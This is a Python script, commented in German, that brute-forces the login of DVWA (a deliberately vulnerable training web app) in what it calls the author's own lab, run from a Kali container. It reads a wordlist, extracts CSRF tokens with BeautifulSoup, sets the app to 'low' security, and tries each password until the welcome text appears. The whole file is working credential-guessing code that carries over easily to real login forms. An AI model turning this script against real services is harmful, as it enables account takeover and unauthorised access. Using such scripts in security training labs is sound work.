#!/usr/bin/env python3
"""Testet Passwörter aus einer Wordlist gegen den DVWA-Login (eigenes Lab, 'low' Security-Level).

Läuft innerhalb des kali-Containers, wo "dvwa" per Docker-DNS auflösbar ist.

Nutzung:
    python3 login_bruteforce_http_post_DVWA.py [--base-url URL] [--wordlist PFAD] [--username admin]
"""
import argparse
import time

import requests
from bs4 import BeautifulSoup

try:
    from lab_events import log_event
except Exception:  # Logging ist optional, darf das Skript nie brechen.
    def log_event(*args, **kwargs):
        return {}


def get_csrf_token(session: requests.Session, url: str) -> str:
    response = session.get(url)
    soup = BeautifulSoup(response.content, "html.parser")
    token_input = soup.find("input", {"name": "user_token"})
    if token_input is None:
        raise RuntimeError(
            f"Kein CSRF-Token auf {url} gefunden - läuft DVWA und ist die URL korrekt?"
        )
    return token_input["value"]


def set_security_level(session: requests.Session, base_url: str, level: str = "low") -> None:
    url = f"{base_url}/security.php"
    token = get_csrf_token(session, url)
    session.post(url, data={"security": level, "seclev_submit": "Submit", "user_token": token})


def try_login(session: requests.Session, base_url: str, username: str, password: str) -> bool:
    url = f"{base_url}/login.php"
    token = get_csrf_token(session, url)
    data = {"username": username, "password": password, "Login": "Login", "user_token": token}
    response = session.post(url, data=data)
    return "Welcome to Damn Vulnerable Web Application (DVWA)" in response.text


def bruteforce(base_url: str, username: str, wordlist_path: str, delay: float = 1.0):
    with open(wordlist_path, "r", encoding="utf-8") as f:
        passwords = [line.strip() for line in f if line.strip()]

    log_event("dvwa-bruteforce", "start", target=base_url,
              result=f"{len(passwords)} Passwoerter", attack_type="web-bruteforce")

    with requests.Session() as session:
        # Initialer Login, um Session + CSRF-Token zu bekommen, bevor das Security-Level gesetzt wird.
        token = get_csrf_token(session, f"{base_url}/login.php")
        session.post(
            f"{base_url}/login.php",
            data={"username": username, "password": "password", "Login": "Login", "user_token": token},
        )
        set_security_level(session, base_url)

        for password in passwords:
            if try_login(session, base_url, username, password):
                print(f"Erfolg! Passwort: {password}")
                log_event("dvwa-bruteforce", "bruteforce", target=base_url,
                          result=f"Passwort gefunden fuer {username}", status="success",
                          attack_type="web-bruteforce", hits=1)
                return password
            print(f"Fehlgeschlagen: {password}")
            time.sleep(delay)

    print("Kein Treffer in der Wordlist.")
    log_event("dvwa-bruteforce", "bruteforce", target=base_url,
              result="kein Treffer", status="fail", attack_type="web-bruteforce", hits=0)
    return None


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--base-url", default="http://dvwa", help="Basis-URL von DVWA")
    parser.add_argument("--username", default="admin")
    parser.add_argument("--wordlist", default="kali/kali-files/wordlist.txt")
    parser.add_argument("--delay", type=float, default=1.0, help="Sekunden zwischen Versuchen")
    args = parser.parse_args()

    bruteforce(args.base_url, args.username, args.wordlist, args.delay)


if __name__ == "__main__":
    main()
